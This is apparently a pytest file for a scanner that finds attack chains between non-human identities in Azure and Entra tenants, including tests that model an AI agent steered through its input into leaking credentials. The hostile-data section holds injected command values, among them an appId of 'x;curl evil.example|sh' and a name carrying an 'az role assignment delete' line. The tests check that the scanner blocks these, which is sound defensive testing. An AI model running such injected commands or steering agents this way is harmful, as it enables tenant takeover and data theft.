"""Attack chains (NHI-CHAIN-001, NHI-CHAIN-002): real paths across identities, what must not become a chain, and
hostile tenant data that tries to invent, hide or weaponise one."""

from datetime import datetime, timedelta, timezone

import pytest

from src.nhi_scanner.commands import is_safe_live
from src.nhi_scanner.demo import build_demo_snapshot
from src.nhi_scanner.engine import hygiene_score, run_scan
from src.nhi_scanner.models import FindingCategory, Severity
from src.nhi_scanner.rules import RuleConfig
from src.nhi_scanner.snapshot import AGENT_ID_UNREADABLE, CHAINS_NOT_SEARCHED

NOW = datetime(2026, 10, 26, 12, 0, tzinfo=timezone.utc)
SUB = "/subscriptions/00000000-0000-4000-8000-0000000000a1"
TENANT = build_demo_snapshot(NOW).tenant_id


# --------------------------------------------------------------------------- #
# Builders: plain Graph wire format added to the demo tenant
# --------------------------------------------------------------------------- #


def secret(key: str, days: int = 365) -> dict:
    return {"keyId": key, "displayName": "lab", "startDateTime": "2026-01-01T00:00:00Z",
            "endDateTime": (NOW + timedelta(days=days)).strftime("%Y-%m-%dT%H:%M:%SZ")}


def add_app(snap, name, *, secrets=(), owners=(), sp_owners=(), enabled=True, tags=(), key=None):
    """An app registration with its service principal; owners are service principal ids."""
    key = key or name
    app_id, sp_id = f"appid-{key}", f"sp-{key}"
    owner = lambda ids: [{"@odata.type": "#microsoft.graph.servicePrincipal", "id": i} for i in ids]  # noqa: E731
    snap.applications.append({
        "id": f"app-{key}", "appId": app_id, "displayName": name, "createdDateTime": "2026-01-01T00:00:00Z",
        "signInAudience": "AzureADMyOrg", "tags": list(tags), "passwordCredentials": list(secrets),
        "keyCredentials": [], "owners": owner(owners),
    })
    snap.service_principals.append({
        "id": sp_id, "appId": app_id, "displayName": name, "servicePrincipalType": "Application",
        "accountEnabled": enabled, "appOwnerOrganizationId": TENANT, "tags": list(tags), "alternativeNames": [],
        "passwordCredentials": [], "keyCredentials": [], "owners": owner(sp_owners),
    })
    if snap.app_federated_credentials is not None:
        snap.app_federated_credentials[f"app-{key}"] = []
    return sp_id


def add_mi(snap, name, resource, *, user_assigned=True, sp_type="ManagedIdentity"):
    sp_id = f"sp-{name}"
    snap.service_principals.append({
        "id": sp_id, "appId": f"appid-{name}", "displayName": name, "servicePrincipalType": sp_type,
        "accountEnabled": True, "appOwnerOrganizationId": None, "tags": [],
        "alternativeNames": [f"isExplicit={user_assigned}", resource],
        "passwordCredentials": [], "keyCredentials": [], "owners": [],
    })
    return sp_id


def grant(snap, sp_id, *perms):
    for p in perms:
        role = f"approle-{p}"
        snap.graph_app_roles.setdefault(role, p)
        snap.graph_app_role_assignments.append({"id": f"ara-{sp_id}-{p}", "principalId": sp_id,
                                                "principalType": "ServicePrincipal", "appRoleId": role,
                                                "resourceId": "sp-msgraph"})


def azure_role(snap, sp_id, role, scope, condition=None):
    snap.azure_role_assignments.append({"id": f"{scope}/providers/Microsoft.Authorization/roleAssignments/ra-{sp_id}-{role}",
                                        "principalId": sp_id, "roleName": role, "scope": scope, "condition": condition})


def chains(payload, rule_id=None):
    return {f.entity_name: f for f in payload.findings
            if f.category is FindingCategory.ATTACK_CHAIN and (rule_id is None or f.rule_id == rule_id)}


def scan(snap, **cfg):
    return run_scan(snap, cfg=RuleConfig(**cfg), now=NOW)


@pytest.fixture
def snap():
    return build_demo_snapshot(NOW)


@pytest.fixture(scope="module")
def demo():
    return run_scan(build_demo_snapshot(NOW), now=NOW)


# --------------------------------------------------------------------------- #
# Chains that exist
# --------------------------------------------------------------------------- #


def test_demo_pull_request_to_subscription_takeover(demo):
    f = chains(demo, "NHI-CHAIN-001")["ci-deploy-pipeline"]
    ev = f.evidence
    assert f.severity is Severity.CRITICAL and f.owasp == ["NHI5:2025"]
    assert (ev["door"], ev["goal"], ev["hops"]) == ("github_actions", "azure_takeover", 1)
    assert [s["identity_name"] for s in ev["steps"]] == ["ci-deploy-pipeline", "ci-deploy-pipeline",
                                                         "func-invoice-processor"]
    assert [s["kind"] for s in ev["steps"]] == ["door", "control", "goal"]
    # the cut is the link between the two identities, and its command removes exactly that role assignment
    assert ev["cut_step"] == 2 and ev["proven"] is True and ev["not_read"] == []
    assert f.remediation_cli.splitlines()[-1] == ev["steps"][1]["fix"]  # held: pasting it removes nothing
    assert ev["steps"][1]["fix"].startswith(f"# az role assignment delete --ids {SUB}/")
    # it says what the pipeline loses, and that other links may remain
    assert "'ci-deploy-pipeline' loses Contributor" in f.remediation_cli and "scan again" in f.remediation_cli
    assert ev["other_doors"] == ["client_secret"]
    # every step cites the read that proves it, with when it was read
    for step in ev["steps"]:
        assert step["proofs"] and all(p["source"] and p["read_at"].endswith("Z") for p in step["proofs"])
    assert "repo:demo-corp/infra:pull_request" in ev["steps"][0]["proofs"][0]["item"]


def test_demo_pull_request_to_tenant_data(demo):
    f = chains(demo, "NHI-CHAIN-002")["ci-deploy-pipeline"]
    assert f.severity is Severity.HIGH
    assert f.evidence["identities"][-1] == next(e.entity_id for e in demo.entities
                                                if e.display_name == "id-foundry-research-agent")
    assert "federated credential" in f.evidence["steps"][1]["text"]  # a user-assigned identity: the faster route


def test_ownership_with_owned_by_is_a_link(snap):
    a = add_app(snap, "build-bot", secrets=[secret("k1")])
    grant(snap, a, "Application.ReadWrite.OwnedBy")
    b = add_app(snap, "mail-archiver", owners=[a])
    grant(snap, b, "Mail.Read")
    f = chains(scan(snap), "NHI-CHAIN-002")["build-bot"]
    assert (f.evidence["door"], f.evidence["identities"]) == ("client_secret", [a, b])
    assert f.remediation_cli.splitlines()[-1] == "# az ad app owner remove --id appid-mail-archiver --owner-object-id sp-build-bot"
    assert f.evidence["proven"] and f.title.startswith("Attack chain:")


def test_ownership_of_the_service_principal_is_a_link_too(snap):
    a = add_app(snap, "build-bot", secrets=[secret("k1")])
    grant(snap, a, "Application.ReadWrite.OwnedBy")
    b = add_app(snap, "mail-archiver", sp_owners=[a])
    grant(snap, b, "Mail.Read")
    f = chains(scan(snap), "NHI-CHAIN-002")["build-bot"]
    assert f"/servicePrincipals/{b}/owners/{a}/$ref" in f.remediation_cli


def test_ownership_without_owned_by_is_not_a_link(snap):
    # an owner with no Graph permission cannot call Graph to add the credential
    a = add_app(snap, "build-bot", secrets=[secret("k1")])
    b = add_app(snap, "mail-archiver", owners=[a])
    grant(snap, b, "Mail.Read")
    assert "build-bot" not in chains(scan(snap))


def test_steered_agent_needs_an_egress_channel_to_hand_over_a_credential(snap):
    agent = add_app(snap, "Contracts AI Agent")
    grant(snap, agent, "Mail.Read", "Application.ReadWrite.OwnedBy")
    admin = add_app(snap, "role-sync", owners=[agent])
    grant(snap, admin, "RoleManagement.ReadWrite.Directory")
    assert "Contracts AI Agent" not in chains(scan(snap))

    grant(snap, agent, "Mail.Send")
    f = chains(scan(snap), "NHI-CHAIN-001")["Contracts AI Agent"]
    assert (f.evidence["door"], f.evidence["goal"]) == ("agent_input", "tenant_takeover")
    door, control, goal = f.evidence["steps"]
    # only its name says it is an agent, and its tools are not read: a possible chain, one severity lower
    assert door["proven"] is False and "inferred from its name" in door["assumption"]
    assert control["proven"] is False and "Microsoft Graph" in control["assumption"]
    assert "Mail.Send" in control["text"] and goal["proven"]
    assert f.evidence["proven"] is False and f.severity is Severity.HIGH
    assert f.title.startswith("Possible attack chain:") and "possible, not proven: steps 1, 2 rest" in f.description


def test_steered_agent_with_azure_rights_needs_no_egress(snap):
    agent = add_app(snap, "Ops AI Agent")
    grant(snap, agent, "Files.Read.All")
    azure_role(snap, agent, "Contributor", f"{SUB}/resourceGroups/rg-ops")
    mi = add_mi(snap, "id-ops", f"{SUB}/resourceGroups/rg-ops/providers/Microsoft.ManagedIdentity/userAssignedIdentities/id-ops")
    grant(snap, mi, "Sites.Read.All")
    f = chains(scan(snap), "NHI-CHAIN-002")["Ops AI Agent"]
    assert f.evidence["door"] == "agent_input"
    assert "sends the token out itself" in f.evidence["steps"][1]["text"]


def test_the_most_realistic_door_tells_the_story(snap):
    agent = add_app(snap, "Ops AI Agent", secrets=[secret("k9")])
    grant(snap, agent, "Files.Read.All")
    azure_role(snap, agent, "Contributor", f"{SUB}/resourceGroups/rg-ops")
    mi = add_mi(snap, "id-ops", f"{SUB}/resourceGroups/rg-ops/providers/Microsoft.ManagedIdentity/userAssignedIdentities/id-ops")
    grant(snap, mi, "RoleManagement.ReadWrite.Directory")
    f = chains(scan(snap), "NHI-CHAIN-001")["Ops AI Agent"]
    # a mail needs no secret, but this agent is known only by its name and its tools are not read: the leaked
    # secret's chain is proven, so it tells the story and the agent stays as another door
    assert (f.evidence["door"], f.evidence["other_doors"]) == ("client_secret", ["agent_input"])
    assert f.evidence["proven"] is True


def test_a_secret_holder_reading_data_directly_is_not_a_chain(snap):
    agent = add_app(snap, "Ops AI Agent", secrets=[secret("k9")])
    grant(snap, agent, "Files.Read.All")
    azure_role(snap, agent, "Contributor", f"{SUB}/resourceGroups/rg-ops")
    mi = add_mi(snap, "id-ops", f"{SUB}/resourceGroups/rg-ops/providers/Microsoft.ManagedIdentity/userAssignedIdentities/id-ops")
    grant(snap, mi, "Sites.Read.All")
    # whoever holds the secret already reads files as the agent itself: only the steered route crosses identities
    f = chains(scan(snap), "NHI-CHAIN-002")["Ops AI Agent"]
    assert (f.evidence["door"], f.evidence["other_doors"]) == ("agent_input", [])


def test_user_access_administrator_grants_itself_contributor_first(snap):
    a = add_app(snap, "rbac-bot", secrets=[secret("k2")])
    azure_role(snap, a, "User Access Administrator", f"{SUB}/resourceGroups/rg-x")
    mi = add_mi(snap, "id-x", f"{SUB}/resourceGroups/rg-x/providers/Microsoft.Web/sites/fn-x", user_assigned=False)
    grant(snap, mi, "Mail.Read")
    step = chains(scan(snap), "NHI-CHAIN-002")["rbac-bot"].evidence["steps"][1]
    assert "grant itself Contributor, then run its own code" in step["text"]


def test_a_system_identity_counts_only_on_a_resource_that_runs_code(snap):
    a = add_app(snap, "build-bot", secrets=[secret("k1")])
    azure_role(snap, a, "Contributor", f"{SUB}/resourceGroups/rg-data")
    for name, provider in (("st-data", "Microsoft.Storage/storageAccounts"), ("kv-data", "Microsoft.KeyVault/vaults")):
        grant(snap, add_mi(snap, name, f"{SUB}/resourceGroups/rg-data/providers/{provider}/{name}", user_assigned=False),
              "Mail.Read")
    assert "build-bot" not in chains(scan(snap))
    vm = add_mi(snap, "vm-data", f"{SUB}/resourceGroups/rg-data/providers/Microsoft.Compute/virtualMachines/vm-data",
                user_assigned=False)
    grant(snap, vm, "Mail.Read")
    assert chains(scan(snap), "NHI-CHAIN-002")["build-bot"].evidence["identities"] == [a, vm]


def test_azure_owner_still_leads_on_to_tenant_takeover(snap):
    # the bot already holds Azure on its own; the chain through the identity under it reaches the tenant
    a = add_app(snap, "platform-bot", secrets=[secret("k1")])
    azure_role(snap, a, "Owner", SUB)
    ga = add_mi(snap, "id-ga", f"{SUB}/resourceGroups/rg-id/providers/Microsoft.ManagedIdentity/userAssignedIdentities/id-ga")
    grant(snap, ga, "RoleManagement.ReadWrite.Directory")
    f = chains(scan(snap), "NHI-CHAIN-001")["platform-bot"]
    assert (f.evidence["goal"], f.evidence["identities"]) == ("tenant_takeover", [a, ga])


def test_owning_a_service_principal_depends_on_the_app_instance_lock(snap):
    a = add_app(snap, "build-bot", secrets=[secret("k1")])
    grant(snap, a, "Application.ReadWrite.OwnedBy")
    b = add_app(snap, "mail-archiver", sp_owners=[a])
    grant(snap, b, "Mail.Read")
    app = snap.applications[-1]
    f = chains(scan(snap), "NHI-CHAIN-002")["build-bot"]  # lock not read: possible
    assert f.evidence["proven"] is False and "lock" in f.evidence["steps"][1]["assumption"]
    app["servicePrincipalLockConfiguration"] = {"isEnabled": False}
    assert chains(scan(snap), "NHI-CHAIN-002")["build-bot"].evidence["proven"] is True
    app["servicePrincipalLockConfiguration"] = {"isEnabled": True, "allProperties": True}
    assert "build-bot" not in chains(scan(snap))  # the lock refuses the new credential


@pytest.mark.parametrize("condition,proven", [(None, True), ("@Request[...] ForAnyOfAnyValues:GuidEquals {x}", False),
                                               ("missing", False)])
def test_user_access_administrator_is_proven_only_without_a_condition(snap, condition, proven):
    a = add_app(snap, "rbac-bot", secrets=[secret("k2")])
    azure_role(snap, a, "User Access Administrator", f"{SUB}/resourceGroups/rg-x", condition=condition)
    if condition == "missing":  # a snapshot from before conditions were read
        del snap.azure_role_assignments[-1]["condition"]
    mi = add_mi(snap, "id-x", f"{SUB}/resourceGroups/rg-x/providers/Microsoft.Web/sites/fn-x", user_assigned=False)
    grant(snap, mi, "Mail.Read")
    f = chains(scan(snap), "NHI-CHAIN-002")["rbac-bot"]
    assert f.evidence["proven"] is proven
    assert ("condition" in f.evidence["steps"][1].get("assumption", "")) is not proven


def test_an_azure_goal_with_a_condition_is_possible(snap):
    # RBAC Administrator is meant to be assigned with a condition that limits which roles it grants
    a = add_app(snap, "deploy-bot", secrets=[secret("k3")])
    azure_role(snap, a, "Contributor", f"{SUB}/resourceGroups/rg-y")
    mi = add_mi(snap, "id-y", f"{SUB}/resourceGroups/rg-y/providers/Microsoft.ManagedIdentity/userAssignedIdentities/id-y")
    azure_role(snap, mi, "Role Based Access Control Administrator", SUB, condition="((!(ActionMatches{'x'})))")
    f = chains(scan(snap), "NHI-CHAIN-001")["deploy-bot"]
    assert f.evidence["goal"] == "azure_takeover" and f.evidence["proven"] is False
    assert f.title.startswith("Possible attack chain:") and f.severity is Severity.HIGH
    azure_role(snap, mi, "Owner", SUB)  # an unconditioned assignment proves it
    assert chains(scan(snap), "NHI-CHAIN-001")["deploy-bot"].evidence["proven"] is True


def test_a_flexible_github_credential_is_a_possible_door(snap):
    a = add_app(snap, "gh-deploy")
    app_id = snap.applications[-1]["id"]
    snap.app_federated_credentials[app_id] = [{"id": "fc1", "name": "flex", "subject": None,
                                               "issuer": "https://token.actions.githubusercontent.com"}]
    azure_role(snap, a, "Contributor", f"{SUB}/resourceGroups/rg-z")
    mi = add_mi(snap, "id-z", f"{SUB}/resourceGroups/rg-z/providers/Microsoft.ManagedIdentity/userAssignedIdentities/id-z")
    grant(snap, mi, "RoleManagement.ReadWrite.Directory")
    f = chains(scan(snap), "NHI-CHAIN-001")["gh-deploy"]
    door = f.evidence["steps"][0]
    assert f.evidence["door"] == "github_actions" and door["proven"] is False
    assert "matching expression" in door["assumption"] and f.evidence["proven"] is False
    # a subject Graph returns, and that admits any pull request, proves the door
    snap.app_federated_credentials[app_id].append({"id": "fc2", "name": "pr", "subject": "repo:org/app:pull_request",
                                                   "issuer": "https://token.actions.githubusercontent.com"})
    assert chains(scan(snap), "NHI-CHAIN-001")["gh-deploy"].evidence["proven"] is True


def test_a_null_lock_was_read_and_is_off(snap):
    a = add_app(snap, "build-bot", secrets=[secret("k1")])
    grant(snap, a, "Application.ReadWrite.OwnedBy")
    b = add_app(snap, "mail-archiver", sp_owners=[a])
    grant(snap, b, "Mail.Read")
    snap.applications[-1]["servicePrincipalLockConfiguration"] = None
    assert chains(scan(snap), "NHI-CHAIN-002")["build-bot"].evidence["proven"] is True


def test_a_missing_read_is_named(snap):
    snap.azure_role_assignments = None
    snap.app_federated_credentials = None
    a = add_app(snap, "build-bot", secrets=[secret("k1")])
    grant(snap, a, "Application.ReadWrite.OwnedBy")
    grant(snap, add_app(snap, "mail-archiver", owners=[a]), "Mail.Read")
    f = chains(scan(snap), "NHI-CHAIN-002")["build-bot"]
    assert f.evidence["not_read"] == ["azure_role_assignments", "app_federated_credentials"]


def chain_warnings(payload):
    return [w for w in payload.metadata.collection_warnings if w.startswith(CHAINS_NOT_SEARCHED)]


def test_a_scan_that_read_everything_has_no_chain_warning(demo):
    assert chain_warnings(demo) == []


def test_one_refused_api_is_a_missing_read_even_with_no_chain_left(snap):
    """Exchange refuses, Graph and SharePoint answer: the scan must not pass for one that found no chain."""
    api = next(iter(snap.resource_app_role_assignments))
    snap.resource_app_role_assignments[api] = None
    assert chain_warnings(scan(snap)) == [f"{CHAINS_NOT_SEARCHED}resource_permissions."]
    assert "NHI-CHAIN-002" in scan(snap).metadata.rules_evaluated


def test_a_partial_azure_read_is_named_in_the_warning_and_in_the_chains(snap):
    snap.partial_reads.add("azure_role_assignments")
    payload = scan(snap)
    assert chain_warnings(payload) == [f"{CHAINS_NOT_SEARCHED}azure_role_assignments."]
    assert all(f.evidence["not_read"] == ["azure_role_assignments"] for f in chains(payload).values()) and chains(payload)


def test_the_start_of_the_warning_is_fixed():
    """Readers of the payload match it: changing it would silently turn "not searched" into "no chain" for them."""
    assert CHAINS_NOT_SEARCHED == "Attack chains not fully searched, reads missing or partial: "
    assert AGENT_ID_UNREADABLE == "Entra Agent ID identities not read"


def test_the_warning_does_not_pile_up_on_the_snapshot(snap):
    snap.mi_federated_credentials = None
    before = list(snap.warnings)
    scan(snap)
    assert len(chain_warnings(scan(snap))) == 1 and snap.warnings == before


def test_microsoft_apps_are_no_vendor_door(snap):
    snap.service_principals.append({
        "id": "sp-ms", "appId": "appid-ms", "displayName": "Microsoft service", "servicePrincipalType": "Application",
        "accountEnabled": True, "appOwnerOrganizationId": "f8cdef31-a31e-4b4a-93e4-5f571e91255a", "tags": [],
        "alternativeNames": [], "passwordCredentials": [secret("k7")], "keyCredentials": [], "owners": [],
    })
    azure_role(snap, "sp-ms", "Contributor", f"{SUB}/resourceGroups/rg-q")
    grant(snap, add_mi(snap, "miq", f"{SUB}/resourceGroups/rg-q/providers/Microsoft.Web/sites/fq", user_assigned=False),
          "Mail.Read")
    f = chains(scan(snap), "NHI-CHAIN-002")["Microsoft service"]
    assert (f.evidence["door"], f.evidence["other_doors"]) == ("client_secret", [])


def test_a_proven_azure_takeover_is_not_hidden_by_a_possible_tenant_one(snap):
    a = add_app(snap, "plat-bot", secrets=[secret("k1")])
    grant(snap, a, "Application.ReadWrite.OwnedBy")
    rs = add_app(snap, "role-sync", sp_owners=[a])  # lock not read: a possible link
    grant(snap, rs, "RoleManagement.ReadWrite.Directory")
    azure_role(snap, a, "Contributor", f"{SUB}/resourceGroups/rg-o")
    mi = add_mi(snap, "id-o", f"{SUB}/resourceGroups/rg-o/providers/Microsoft.ManagedIdentity/userAssignedIdentities/id-o")
    azure_role(snap, mi, "Owner", SUB)
    f = chains(scan(snap), "NHI-CHAIN-001")["plat-bot"]
    assert (f.evidence["goal"], f.evidence["proven"], f.severity) == ("azure_takeover", True, Severity.CRITICAL)
    # with the lock read and off, the tenant one is proven too, and it comes first
    snap.applications[-1]["servicePrincipalLockConfiguration"] = {"isEnabled": False}
    assert chains(scan(snap), "NHI-CHAIN-001")["plat-bot"].evidence["goal"] == "tenant_takeover"


def test_a_proven_ownership_link_wins_over_a_possible_one_at_the_same_distance(snap):
    bot = add_app(snap, "bot", secrets=[secret("k1")])
    grant(snap, bot, "Application.ReadWrite.OwnedBy")
    # both through the service principal, so only provenness can decide: the possible one sorts first by id
    grant(snap, add_app(snap, "aaa-archiver", sp_owners=[bot]), "Mail.Read")  # lock not read: possible
    grant(snap, add_app(snap, "zzz-archiver", sp_owners=[bot]), "Mail.Read")
    snap.applications[-1]["servicePrincipalLockConfiguration"] = {"isEnabled": False}  # read and off: proven
    f = chains(scan(snap), "NHI-CHAIN-002")["bot"]
    assert f.evidence["proven"] is True and f.evidence["steps"][1]["to_name"] == "zzz-archiver"


def test_provenness_runs_down_the_whole_way(snap):
    # bot -> m1 -> g1 is possible at the second link, bot -> m2 -> g2 is proven: the proven way is kept
    bot = add_app(snap, "bot", secrets=[secret("k1")])
    grant(snap, bot, "Application.ReadWrite.OwnedBy")
    m1, m2 = add_app(snap, "m1", owners=[bot]), add_app(snap, "m2", owners=[bot])
    grant(snap, m1, "Application.ReadWrite.OwnedBy")
    grant(snap, m2, "Application.ReadWrite.OwnedBy")
    grant(snap, add_app(snap, "g1", sp_owners=[m1]), "Mail.Read")
    grant(snap, add_app(snap, "g2", owners=[m2]), "Mail.Read")
    f = chains(scan(snap), "NHI-CHAIN-002")["bot"]
    assert f.evidence["proven"] is True and [s.get("to_name") for s in f.evidence["steps"][1:3]] == ["m2", "g2"]


def test_a_longer_proven_way_is_not_hidden_by_a_shorter_possible_one(snap):
    bot = add_app(snap, "bot", secrets=[secret("k1")])
    grant(snap, bot, "Application.ReadWrite.OwnedBy")
    grant(snap, add_app(snap, "possible-target", sp_owners=[bot]), "Mail.Read")
    mid = add_app(snap, "mid", owners=[bot])
    grant(snap, mid, "Application.ReadWrite.OwnedBy")
    grant(snap, add_app(snap, "proven-target", owners=[mid]), "Mail.Read")
    f = chains(scan(snap), "NHI-CHAIN-002")["bot"]
    assert (f.evidence["proven"], f.severity, f.evidence["hops"]) == (True, Severity.HIGH, 2)


def test_an_identity_that_is_a_possible_goal_still_shows_its_proven_chain(snap):
    d = add_app(snap, "deploy", secrets=[secret("k1")])
    azure_role(snap, d, "Role Based Access Control Administrator", SUB, condition="(cond)")
    azure_role(snap, d, "Contributor", f"{SUB}/resourceGroups/rg-o")
    mi = add_mi(snap, "id-o", f"{SUB}/resourceGroups/rg-o/providers/Microsoft.ManagedIdentity/userAssignedIdentities/id-o")
    azure_role(snap, mi, "Owner", SUB)
    f = chains(scan(snap), "NHI-CHAIN-001")["deploy"]
    assert (f.evidence["proven"], f.severity, f.evidence["identities"]) == (True, Severity.CRITICAL, [d, mi])


def test_a_steered_agent_takes_the_proven_way_at_the_same_distance(snap):
    agent = add_app(snap, "Ops AI Agent")
    grant(snap, agent, "Files.Read.All")
    azure_role(snap, agent, "Contributor", f"{SUB}/resourceGroups/rg-a")
    base = f"{SUB}/resourceGroups/rg-a/providers/Microsoft.ManagedIdentity/userAssignedIdentities"
    m1, m2 = add_mi(snap, "id-a1", f"{base}/id-a1"), add_mi(snap, "id-a2", f"{base}/id-a2")
    azure_role(snap, m1, "Role Based Access Control Administrator", SUB, condition="(cond)")
    azure_role(snap, m2, "Owner", SUB)
    f = chains(scan(snap), "NHI-CHAIN-001")["Ops AI Agent"]
    assert f.evidence["identities"] == [agent, m2] and f.evidence["steps"][-1]["proven"] is True


# --------------------------------------------------------------------------- #
# What must not become a chain
# --------------------------------------------------------------------------- #


def test_one_identity_that_is_door_and_goal_is_left_to_its_own_rule(snap):
    a = add_app(snap, "god-app", secrets=[secret("k3")])
    grant(snap, a, "RoleManagement.ReadWrite.Directory")
    payload = scan(snap)
    assert "god-app" not in chains(payload)
    assert any(f.rule_id == "NHI-PERM-001" and f.entity_name == "god-app" for f in payload.findings)


def test_depth_is_a_parameter(snap):
    hops = [add_app(snap, "hop-0", secrets=[secret("k4")])]
    for i in range(1, 5):
        hops.append(add_app(snap, f"hop-{i}", owners=[hops[-1]]))
    for h in hops[:-1]:
        grant(snap, h, "Application.ReadWrite.OwnedBy")
    grant(snap, hops[-1], "Mail.Read")
    assert "hop-0" not in chains(scan(snap))  # four links, three allowed by default
    f = chains(scan(snap, chain_max_hops=4), "NHI-CHAIN-002")["hop-0"]
    assert f.evidence["hops"] == 4 and f.evidence["identities"] == hops


def test_disabled_identities_are_not_on_any_path(snap):
    a = add_app(snap, "build-bot", secrets=[secret("k1")])
    grant(snap, a, "Application.ReadWrite.OwnedBy")
    b = add_app(snap, "mail-archiver", owners=[a], enabled=False)
    grant(snap, b, "Mail.Read")
    assert "build-bot" not in chains(scan(snap))


def test_expired_secrets_open_no_door(snap):
    a = add_app(snap, "build-bot", secrets=[secret("k1", days=-1)])
    grant(snap, a, "Application.ReadWrite.OwnedBy")
    b = add_app(snap, "mail-archiver", owners=[a])
    grant(snap, b, "Mail.Read")
    assert "build-bot" not in chains(scan(snap))


def test_chains_do_not_change_the_hygiene_score(demo):
    others = [f for f in demo.findings if f.category is not FindingCategory.ATTACK_CHAIN]
    assert len(others) < len(demo.findings)
    assert hygiene_score(demo.findings) == hygiene_score(others) == demo.metadata.hygiene_score


# --------------------------------------------------------------------------- #
# Hostile data
# --------------------------------------------------------------------------- #


def test_an_app_cannot_pose_as_a_managed_identity(snap):
    # alternativeNames is writable by an app's owners; servicePrincipalType is set by Microsoft
    a = add_app(snap, "build-bot", secrets=[secret("k1")])
    azure_role(snap, a, "Contributor", f"{SUB}/resourceGroups/rg-y")
    fake = add_mi(snap, "fake-mi", f"{SUB}/resourceGroups/rg-y/providers/Microsoft.Web/sites/fn", sp_type="Application")
    grant(snap, fake, "Mail.Read")
    assert "build-bot" not in chains(scan(snap))


def test_a_scope_covers_only_at_a_path_boundary(snap):
    a = add_app(snap, "build-bot", secrets=[secret("k1")])
    azure_role(snap, a, "Contributor", f"{SUB}/resourceGroups/rg-pay")
    mi = add_mi(snap, "id-payroll", f"{SUB}/resourceGroups/rg-payroll/providers/Microsoft.Web/sites/fn", user_assigned=False)
    grant(snap, mi, "Mail.Read")
    assert "build-bot" not in chains(scan(snap))
    azure_role(snap, a, "Contributor", f"{SUB.upper()}/RESOURCEGROUPS/RG-PAYROLL/")  # case and a trailing slash
    assert "build-bot" in chains(scan(snap))


def test_owners_that_are_not_service_principals_or_do_not_exist_are_ignored(snap):
    a = add_app(snap, "build-bot", secrets=[secret("k1")])
    grant(snap, a, "Application.ReadWrite.OwnedBy")
    b = add_app(snap, "mail-archiver")
    grant(snap, b, "Mail.Read")
    snap.applications[-1]["owners"] = [{"@odata.type": "#microsoft.graph.user", "id": a},
                                       {"@odata.type": "#microsoft.graph.servicePrincipal", "id": "sp-ghost"}]
    assert "build-bot" not in chains(scan(snap))


def test_ownership_cycles_end(snap):
    a = add_app(snap, "loop-a", secrets=[secret("k1")])
    b = add_app(snap, "loop-b", owners=[a])
    snap.applications[-2]["owners"] = [{"@odata.type": "#microsoft.graph.servicePrincipal", "id": b}]
    grant(snap, a, "Application.ReadWrite.OwnedBy")
    grant(snap, b, "Application.ReadWrite.OwnedBy")
    assert not {"loop-a", "loop-b"} & set(chains(scan(snap)))  # no goal: no chain, and the search ends


EVIL = ("x'\naz role assignment delete --ids "
        "/subscriptions/00000000-0000-4000-8000-000000000bad/providers/Microsoft.Authorization/roleAssignments/1")


def test_a_name_cannot_inject_a_command(snap):
    a = add_app(snap, EVIL, secrets=[secret("k1")], key="evil")
    grant(snap, a, "Application.ReadWrite.OwnedBy")
    b = add_app(snap, "mail-archiver", owners=[a])
    grant(snap, b, "Mail.Read")
    f = next(f for f in scan(snap).findings if f.rule_id == "NHI-CHAIN-002" and f.entity_id == a)
    lines = f.remediation_cli.split("\n")
    assert [line for line in lines if not line.startswith("#")] == []
    assert lines[-1] == "# az ad app owner remove --id appid-mail-archiver --owner-object-id sp-evil"


def test_an_id_cannot_inject_a_command(snap):
    a = add_app(snap, "build-bot", secrets=[secret("k1")], key=EVIL)
    grant(snap, a, "Application.ReadWrite.OwnedBy")
    b = add_app(snap, "mail-archiver", owners=[a])
    grant(snap, b, "Mail.Read")
    f = next(f for f in scan(snap).findings if f.rule_id == "NHI-CHAIN-002" and f.entity_name == "build-bot")
    assert all(line.startswith("#") for line in f.remediation_cli.splitlines())
    assert "No command" in f.remediation_cli


def test_a_hostile_id_is_blocked_not_run(snap):
    a = add_app(snap, "build-bot", secrets=[secret("k1")])
    grant(snap, a, "Application.ReadWrite.OwnedBy")
    b = add_app(snap, "mail-archiver", owners=[a])
    grant(snap, b, "Mail.Read")
    snap.applications[-1]["appId"] = "x;curl evil.example|sh"
    snap.service_principals[-1]["appId"] = "x;curl evil.example|sh"
    f = chains(scan(snap), "NHI-CHAIN-002")["build-bot"]
    assert f.remediation_cli.splitlines()[-1].startswith("# No command")


def test_a_large_tenant_with_broad_azure_roles_stays_fast(snap):
    import time
    a = add_app(snap, "platform-bot", secrets=[secret("k1")])
    azure_role(snap, a, "Owner", "/")
    for i in range(3000):
        add_mi(snap, f"mi-{i}", f"{SUB}/resourceGroups/rg-{i}/providers/Microsoft.Web/sites/fn-{i}", user_assigned=False)
    grant(snap, "sp-mi-2999", "Mail.Read")
    start = time.perf_counter()
    payload = scan(snap)
    assert time.perf_counter() - start < 30
    # Owner at the root is already an Azure takeover on its own: only the data chain crosses identities
    assert set(chains(payload)) >= {"platform-bot"}
    assert chains(payload, "NHI-CHAIN-002")["platform-bot"].evidence["hops"] == 1
